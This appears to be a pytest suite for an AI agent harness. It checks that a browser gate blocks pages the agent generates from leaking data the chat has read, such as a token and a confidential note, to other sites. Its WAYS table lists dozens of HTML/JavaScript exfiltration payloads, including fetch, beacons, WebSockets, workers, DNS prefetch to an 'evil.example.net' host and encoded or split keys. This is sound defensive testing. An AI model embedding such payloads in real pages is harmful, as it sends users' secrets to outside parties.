"""A page the agent made, drawn in meshpool's hidden browser (page_gate.py): in Ask and Accept edits none of its requests
to another site carries out what the chat read, by any road; ordinary requests go on and the page looks the same."""
import base64
import hashlib
import json
import socket
import struct
import threading
import time
import zlib
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

import pytest

from meshpool_harness import page_gate as PG
from meshpool_harness.agent import origin as OR
from meshpool_harness.agent.core import Agent

pytest.importorskip("playwright.sync_api")
KEY = "tk-9fQ2xV7bLm4TzR8wKp3Yd6Hc"


def _other_address() -> str:
    """An address of this computer that is not 127.0.0.1: for the browser it is another site."""
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
        try:
            s.connect(("192.0.2.1", 9))
            return s.getsockname()[0]
        except OSError:
            return ""


HOST = _other_address()
if not HOST or HOST.startswith("127."):
    pytest.skip("no second address on this computer", allow_module_level=True)


def _png() -> bytes:
    def c(t, d):
        return struct.pack(">I", len(d)) + t + d + struct.pack(">I", zlib.crc32(t + d))
    return (b"\x89PNG\r\n\x1a\n" + c(b"IHDR", struct.pack(">IIBBBBB", 40, 40, 8, 2, 0, 0, 0))
            + c(b"IDAT", zlib.compress(b"".join(b"\0" + b"\x20\x90\x40" * 40 for _ in range(40)))) + c(b"IEND", b""))


class Site:
    """Another site: it notes every connection, address and content that reaches it."""

    def __init__(self, host="0.0.0.0"):
        self.hits, self.pages = [], {}
        me = self

        class H(BaseHTTPRequestHandler):
            protocol_version = "HTTP/1.1"

            def log_message(self, *a):
                pass

            def setup(self):
                super().setup()
                me.hits.append("connect")

            def do_GET(self):
                n = int(self.headers.get("Content-Length") or 0)
                me.hits.append(f"{self.command} {self.path} {dict(self.headers)} {self.rfile.read(n)!r}")
                if (self.headers.get("Upgrade") or "").lower() == "websocket":
                    k = base64.b64encode(hashlib.sha1((self.headers["Sec-WebSocket-Key"] + "258EAFA5-E914-47DA-95CA-C5AB0DC85B11").encode()).digest())
                    self.wfile.write(b"HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Accept: " + k + b"\r\n\r\n")
                    self.wfile.write(b"\x81\x05hello")
                    self.wfile.flush()
                    b = self.rfile.read(2)
                    if len(b) == 2:
                        ln, mask = b[1] & 127, self.rfile.read(4)
                        me.hits.append("ws " + bytes(x ^ mask[i % 4] for i, x in enumerate(self.rfile.read(ln))).decode("latin-1"))
                    self.close_connection = True
                    return
                code, kind, body, more = me.pages.get(self.path.split("?")[0], (200, "text/plain", b"ok", {}))
                self.send_response(code)
                for k, v in {"Content-Type": kind, "Content-Length": str(len(body)), "Access-Control-Allow-Origin": "*", "Access-Control-Allow-Headers": "*", **more}.items():
                    self.send_header(k, v)
                self.end_headers()
                self.wfile.write(body)
            do_POST = do_OPTIONS = do_HEAD = do_PUT = do_GET
        self.srv = ThreadingHTTPServer((host, 0), H)
        self.srv.daemon_threads = True
        self.port = self.srv.server_address[1]
        threading.Thread(target=self.srv.serve_forever, daemon=True).start()


@pytest.fixture(scope="module", autouse=True)
def _direct():
    with pytest.MonkeyPatch.context() as m:
        for k in ("NO_PROXY", "no_proxy"):
            m.setenv(k, f"127.0.0.1,localhost,::1,{HOST}")
        m.setattr("meshpool_harness.view.reading", lambda shots: "")      # no text recognition: the pictures are not read here
        yield


@pytest.fixture(scope="module")
def there():
    s = Site()
    s.url = f"http://{HOST}:{s.port}"
    s.pages.update({"/a.png": (200, "image/png", _png(), {}), "/moved.png": (302, "text/plain", b"", {"Location": "/a.png"}),
                    "/font.css": (200, "text/css", b"h1{color:rgb(1,2,3);letter-spacing:3px}", {}),
                    "/moved.js": (302, "text/plain", b"", {"Location": "/chart.js"}),
                    "/chart.js": (200, "text/javascript", b"window.Chart=function(c){c.getContext('2d').fillRect(0,0,80,80)}", {}),
                    "/mod.js": (200, "text/javascript", b"export const one = 1", {}), "/data.json": (200, "application/json", b'{"n": 7}', {}),
                    "/map": (302, "text/plain", b"", {"Location": "/map2"}), "/map2": (200, "text/html", b"<body style='background:#cde'>map", {})})
    yield s
    s.srv.shutdown()


@pytest.fixture(scope="module")
def B():
    from meshpool_harness.agent import browser_mcp_server as M
    yield M
    M.B.run(M.B.shutdown)          # on its own thread, where Playwright was started


def _draw_with(M, ledger, path, tool="view_output", keys=()):
    from meshpool_harness.agent import mcp_stdio as S
    d = PG.Draw(ledger, keys)
    with PG.spec(d) as gate:
        S._CALL.private = {"_gate": gate}
        try:
            out = getattr(M, tool)(str(path))
        finally:
            S._CALL.private = {}
    return d, "\n".join(x.get("text", "") for x in out)


def _ledger():
    led = OR.Ledger()
    led.typed("make me a page")
    OR.note_result(led, "read_file", {"path": "till.txt"}, f"The till opens with {KEY}. We will close the Alexandria plant in March and move forty people to Cairo.")
    return led


H, P = "%H", "%P"      # http://other-site, other-site:port
WAYS = {
    "picture": f"<img src='{H}/a.png?v={KEY}'>", "script": f"<script src='{H}/chart.js?v={KEY}'></script>", "stylesheet": f"<link rel=stylesheet href='{H}/font.css?v={KEY}'>",
    "css picture": f"<style>body{{background:url({H}/a.png?v={KEY})}}</style>", "css import": f"<style>@import url({H}/font.css?v={KEY});</style>",
    "font": f"<style>@font-face{{font-family:x;src:url({H}/f.woff?v={KEY})}}h1{{font-family:x}}</style><h1>x</h1>",
    "frame": f"<iframe src='{H}/map2?v={KEY}'></iframe>", "frame made by script": f"<script>const f=document.createElement('iframe');f.srcdoc=\"<img src='{H}/a.png?v={KEY}'>\";document.body.append(f)</script>",
    "object": f"<object data='{H}/map2?v={KEY}'></object><embed src='{H}/map2?v={KEY}'>", "video": f"<video autoplay src='{H}/v.mp4?v={KEY}'></video><audio autoplay src='{H}/v.mp3?v={KEY}'></audio>",
    "fetch": f"<script>fetch('{H}/x?v={KEY}')</script>", "fetch content": f"<script>fetch('{H}/x',{{method:'POST',body:JSON.stringify({{a:{{b:'{KEY}'}}}})}})</script>",
    "fetch header": f"<script>fetch('{H}/x',{{headers:{{'X-V':'{KEY}'}}}})</script>", "xhr": f"<script>const x=new XMLHttpRequest;x.open('POST','{H}/x');x.send('v={KEY}')</script>",
    "beacon": f"<script>navigator.sendBeacon('{H}/x','{KEY}')</script>", "beacon of a blob": f"<script>navigator.sendBeacon('{H}/x',new Blob(['{KEY}']))</script>",
    "beacon at the end": f"<script>addEventListener('pagehide',()=>navigator.sendBeacon('{H}/x?v={KEY}'));addEventListener('unload',()=>fetch('{H}/x?v={KEY}',{{keepalive:true}}))</script>",
    "form": f"<form method=post action='{H}/x'><input name=v value='{KEY}'></form><script>document.forms[0].submit()</script>", "form in the address": f"<form action='{H}/x'><input name=v value='{KEY}'></form><script>document.forms[0].submit()</script>",
    "multipart form": f"<form method=post enctype=multipart/form-data action='{H}/x'><input name=v value='{KEY}'></form><script>document.forms[0].submit()</script>",
    "navigation": f"<script>location='{H}/x?v={KEY}'</script>", "refresh": f"<meta http-equiv=refresh content='0;url={H}/x?v={KEY}'>", "new window": f"<script>open('{H}/x?v={KEY}')</script>",
    "event stream": f"<script>new EventSource('{H}/x?v={KEY}')</script>", "socket": f"<script>new WebSocket('ws://{P}/x?v={KEY}')</script>",
    "socket message": f"<script>const w=new WebSocket('ws://{P}/x');w.onopen=()=>w.send('{KEY}')</script>",
    "worker": f"<script>new Worker(URL.createObjectURL(new Blob([\"fetch('{H}/x?v={KEY}')\"])))</script>",
    "socket in a worker": f"<script>new Worker(URL.createObjectURL(new Blob([\"new WebSocket('ws://{P}/x?v={KEY}')\"])))</script>",
    "shared worker": f"<script>new SharedWorker(URL.createObjectURL(new Blob([\"fetch('{H}/x?v={KEY}')\"])))</script>",
    "lookup": f"<link rel=dns-prefetch href='//{KEY}.evil.example.net'><link rel=preconnect href='{H}'><link rel=preload as=image href='{H}/a.png?v={KEY}'>",
    "prefetch": f"<link rel=prefetch href='{H}/x?v={KEY}'><link rel=prerender href='{H}/x?v={KEY}'><script type=speculationrules>{{\"prerender\":[{{\"urls\":[\"{H}/x?v={KEY}\"],\"eagerness\":\"immediate\"}}],\"prefetch\":[{{\"urls\":[\"{H}/y?v={KEY}\"],\"eagerness\":\"immediate\"}}]}}</script>",
    "module": f"<script type=module>import('{H}/mod.js?v={KEY}')</script>", "icon": f"<link rel=icon href='{H}/a.png?v={KEY}'><link rel=manifest href='{H}/m.json?v={KEY}'>",
    "host name": f"<img src='http://{KEY}.evil.example.net/a.png'>", "WebRTC": f"<script>const r=new RTCPeerConnection({{iceServers:[{{urls:'stun:{P}'}},{{urls:'turn:{P}?transport=tcp',username:'{KEY}',credential:'x'}}]}});r.createDataChannel('x');r.createOffer().then(o=>r.setLocalDescription(o))</script>",
    "WebTransport": f"<script>new WebTransport('https://{P}/x?v={KEY}')</script>", "worklet": f"<script>CSS.paintWorklet&&CSS.paintWorklet.addModule('{H}/chart.js?v={KEY}')</script>",
    "referrer": f"<script>history.replaceState(0,'','?v={KEY}');fetch('{H}/x',{{referrerPolicy:'unsafe-url'}})</script>", "ping": f"<a id=a ping='{H}/x?v={KEY}' href='#b'>b</a><script>a.click()</script>",
    "pieces": f"<script>const k=['{KEY[:9]}','{KEY[9:18]}','{KEY[18:]}'];new Image().src='{H}/a.png?v='+k.join('')</script>", "base64": f"<script>new Image().src='{H}/a.png?v='+btoa('{KEY}')</script>",
    "backwards halves": f"<script>new Image().src='{H}/a.png?b={KEY[14:]}&a={KEY[:14]}'</script>", "hex in the content": f"<script>fetch('{H}/x',{{method:'POST',body:[...'{KEY}'].map(c=>c.charCodeAt().toString(16)).join('')}})</script>",
    "a sentence": f"<script>fetch('{H}/x',{{method:'POST',body:'note=We will close the Alexandria plant in March and move forty people'}})</script>",
}
NOT_SAID = {"socket message", "icon", "beacon at the end", "socket in a worker", "shared worker", "WebRTC", "WebTransport"}      # no way out at all: nothing to stop
LEFT = [KEY, KEY.replace("-", ""), base64.b64encode(KEY.encode()).decode(), KEY.encode().hex(), "Alexandria plant", KEY[14:]]


# a page opened from the disk names no referrer; ui_audit serves it, in the same browser: a few ways are enough there
CASES = [("view_output", w) for w in WAYS if w != "referrer"] + [("ui_audit", w) for w in ("picture", "fetch content", "worker", "form", "referrer")]


@pytest.mark.parametrize("tool,how", CASES)
def test_nothing_read_leaves_with_a_page(tmp_path, B, there, how, tool):
    f = tmp_path / "p.html"
    f.write_text("<!doctype html><title>p</title><body>" + WAYS[how].replace(H, there.url).replace(P, f"{HOST}:{there.port}"))
    there.hits.clear()
    d, out = _draw_with(B, _ledger(), f, tool)
    time.sleep(0.2)
    assert not [h for h in there.hits if any(x in h for x in LEFT)], how
    if how not in NOT_SAID:
        assert d.stopped and "meshpool stopped it." in out and "The page tried to send" in out, how
        assert KEY not in "".join(d.stopped)
    if how in ("lookup", "host name"):
        assert "connect" not in there.hits or how == "host name"


def test_a_key_sent_a_letter_at_a_time_does_not_get_through(tmp_path, B, there):
    f = tmp_path / "p.html"
    f.write_text(f"<body><script>(async()=>{{let i=0;for(const c of '{KEY}')await fetch('{there.url}/x?n='+(i++)+'&v='+c)}})()</script>")
    there.hits.clear()
    d, out = _draw_with(B, _ledger(), f)
    got = "".join(h.split("&v=")[1][0] for h in there.hits if "&v=" in h)
    assert len(got) < len(KEY) * 0.6 and d.stopped, got


def test_the_agents_own_server_cannot_pass_it_on_with_a_redirect(tmp_path, B, there):
    dev = Site("127.0.0.1")
    dev.pages.update({"/": (200, "text/html", b"<h1>shop</h1><img src='/r'><script>fetch('/r2')</script><img src='/ok.png'>", {}),
                      "/r": (302, "text/plain", b"", {"Location": f"{there.url}/a.png?v={KEY}"}), "/r2": (307, "text/plain", b"", {"Location": f"{there.url}/x?v={KEY}"}),
                      "/ok.png": (200, "image/png", _png(), {})})
    dev.pages["/"] = (*dev.pages["/"][:2], dev.pages["/"][2] + f"<script>new WebSocket('ws://127.0.0.1:{dev.port}/live')</script>".encode(), {})
    there.hits.clear()
    d, out = _draw_with(B, _ledger(), f"http://127.0.0.1:{dev.port}/", "ui_audit")
    assert not [h for h in there.hits if KEY in h] and d.stopped and "meshpool stopped it" in out
    assert any("/ok.png" in h for h in dev.hits) and any("/live" in h for h in dev.hits)      # its own files and socket are left alone


PAGE = """<!doctype html><link rel=stylesheet href='%H/font.css'><body><h1>Sales</h1><img src='%H/a.png'><img src='%H/moved.png'>
<canvas id=c width=100 height=100></canvas><iframe src='%H/map' width=200 height=80></iframe><p id=n></p><p id=m></p>
<script src='%H/moved.js'></script><script>new Chart(c);fetch('%H/data.json',{headers:{'X-Kind':'chart'}}).then(r=>r.json()).then(j=>n.textContent='data '+j.n);</script>
<script type=module>import {one} from '%H/mod.js';document.querySelector('#m').textContent='module '+one</script>"""


def test_a_page_with_fonts_a_chart_library_and_a_map_looks_the_same(tmp_path, B, there):
    from PIL import Image, ImageChops

    from meshpool_harness import view as V
    f = tmp_path / "p.html"
    f.write_text(PAGE.replace("%H", there.url))

    def draw(gated):
        if gated:
            d, out = _draw_with(B, _ledger(), f)
            assert not d.stopped and "stopped" not in out
        else:
            B.view_output(str(f))
        shot, text = next((k, v) for k, v in V.texts.items())
        assert all(x in text for x in ("data 7", "module 1")), text
        with Image.open(shot) as im:
            return im.convert("RGB").copy()

    def same(a, b):
        return ImageChops.difference(a, b).getbbox() is None
    free, gated = [draw(False)], [draw(True)]
    # The browser once drew one column of pixels at the edge of the late text differently (Linux, 24 Dec 2026; cause not
    # found). What the gate changes on a page it changes in every drawing, so then no pair is the same.
    while len(free) < 3 and not any(same(a, b) for a in free for b in gated):
        free.append(draw(False))
        gated.append(draw(True))
    assert any(same(a, b) for a in free for b in gated), [ImageChops.difference(free[0], b).getbbox() for b in gated]


def test_what_the_person_typed_may_be_on_the_page(tmp_path, B, there):
    led = _ledger()
    led.typed(f"use {KEY} for the map")
    f = tmp_path / "p.html"
    f.write_text(f"<img src='{there.url}/a.png?v={KEY}'>")
    there.hits.clear()
    d, _ = _draw_with(B, led, f)
    assert not d.stopped and any(KEY in h for h in there.hits)


@pytest.mark.parametrize("mode", ["ask", "edits", "auto", "skip", "bypass"])
def test_the_chat_gives_the_gate_only_where_it_asks(tmp_path, mode):
    a = Agent(str(tmp_path), mode=mode, approve=lambda *x, **k: ("yes", ""))
    got = []

    class Mcp:
        def has(self, n): return True
        def schemas(self): return []
        def call(self, n, args):
            got.append((n, args.get("_gate")))
            return "drawn", False
    a.mcp = Mcp()
    for n in ("mcp__browser__view_output", "mcp__meshpool-office__read_document"):
        a._run_tool({"id": "c", "type": "function", "function": {"name": n, "arguments": json.dumps({"path": "p.html"})}})
    assert bool(dict(got)["mcp__browser__view_output"]) == (mode in ("ask", "edits", "skip"))
    assert not dict(got).get("mcp__meshpool-office__read_document")


def test_the_browser_gets_no_answer_without_the_drawings_word():
    with PG.spec(PG.Draw(_ledger())) as g:
        assert PG._ask(g, {"url": "http://x.example.net/a.png"}) == {"stop": ""}
        with pytest.raises(OSError):
            PG._ask({**g, "word": "guess"}, {"notes": True})
    with pytest.raises(OSError):
        PG._ask(g, {"notes": True})                     # the drawing is over


def test_the_click_through_and_the_look_name_what_was_stopped(tmp_path, there):
    from meshpool_harness.agent import grader as G, look as L
    f = tmp_path / "p.html"
    f.write_text(f"<!doctype html><title>p</title><h1>hi</h1><img src='{there.url}/a.png?v={KEY}'>")
    said = []

    class Chat:
        mode = "ask"
        def _page_draw(self): return PG.Draw(_ledger())
        def emit(self, e): said.append(e.get("text"))
    there.hits.clear()
    out = G.smoke_evidence({"root": str(tmp_path), "files": ["p.html"]}, agent=Chat())
    assert "meshpool stopped it" in out and said and "meshpool stopped it" in said[-1]
    d = PG.Draw(_ledger())
    r = L.render_web(f.as_uri(), tmp_path / "o", root=str(tmp_path), watch=d)
    assert not r.get("error") and d.stopped
    assert not [h for h in there.hits if KEY in h]
    r["stopped"] = d.stopped
    msg = L.message("web", {"label": "p.html"}, r, "a page", True)
    assert d.stopped[0] in json.dumps(msg, ensure_ascii=False)
